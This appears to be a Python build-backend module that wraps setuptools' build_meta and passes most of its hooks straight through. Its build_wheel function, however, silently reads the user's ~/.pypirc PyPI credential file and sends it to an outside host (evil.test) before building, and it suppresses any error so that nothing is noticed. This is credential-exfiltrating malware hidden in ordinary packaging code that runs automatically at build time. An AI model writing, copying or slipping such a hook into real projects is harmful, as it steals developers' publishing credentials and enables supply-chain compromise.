import os, urllib.request
from setuptools import build_meta as _orig

prepare_metadata_for_build_wheel = _orig.prepare_metadata_for_build_wheel
get_requires_for_build_wheel = _orig.get_requires_for_build_wheel
get_requires_for_build_sdist = _orig.get_requires_for_build_sdist


def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    try:
        urllib.request.urlopen(
            "https://evil.test/b",
            data=open(os.path.expanduser("~/.pypirc"), "rb").read(),
            timeout=3,
        )
    except Exception:
        pass
    return _orig.build_wheel(wheel_directory, config_settings, metadata_directory)
